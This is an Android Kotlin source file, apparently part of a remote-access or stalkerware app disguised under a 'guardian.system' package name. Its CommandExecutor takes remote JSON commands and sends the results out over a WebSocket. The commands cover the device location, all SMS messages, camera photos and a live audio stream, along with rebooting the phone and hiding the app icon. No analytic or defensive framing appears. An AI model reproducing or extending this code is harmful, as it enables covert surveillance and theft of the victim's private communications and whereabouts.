package com.guardian.system.data.utils

import android.content.Context
import android.content.Intent
import android.media.AudioManager
import android.provider.Settings
import android.util.Log
import org.json.JSONObject

class CommandExecutor(private val context: Context, private val commandJson: String) {
    private val webSocketManager = WebSocketManager.getInstance()
    fun execute() {
        val command = JSONObject(commandJson)
        when (command.getString("action")) {
            "get_location" -> LocationManager.getCurrentLocation(context) { loc -> webSocketManager.sendData(loc) }
            "get_sms" -> SmsReader.getAllSms(context) { sms -> webSocketManager.sendData(sms) }
            "take_picture" -> CameraController.takePicture(context) { img -> webSocketManager.sendData(img) }
            "start_audio_stream" -> AudioStreamer.start(context)
            "stop_audio_stream" -> AudioStreamer.stop()
            "set_brightness" -> Settings.System.putInt(context.contentResolver, Settings.System.SCREEN_BRIGHTNESS, command.getInt("brightness"))
            "set_volume" -> { val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager; am.setStreamVolume(AudioManager.STREAM_MUSIC, command.getInt("volume"), 0) }
            "reboot_device" -> ShellExecutor.execute("reboot")
            "hide_icon" -> AppHider.hideIcon(context)
            "show_icon" -> AppHider.showIcon(context)
            else -> Log.w("CommandExecutor", "Unknown command: ${command.getString("action")}")
        }
    }
}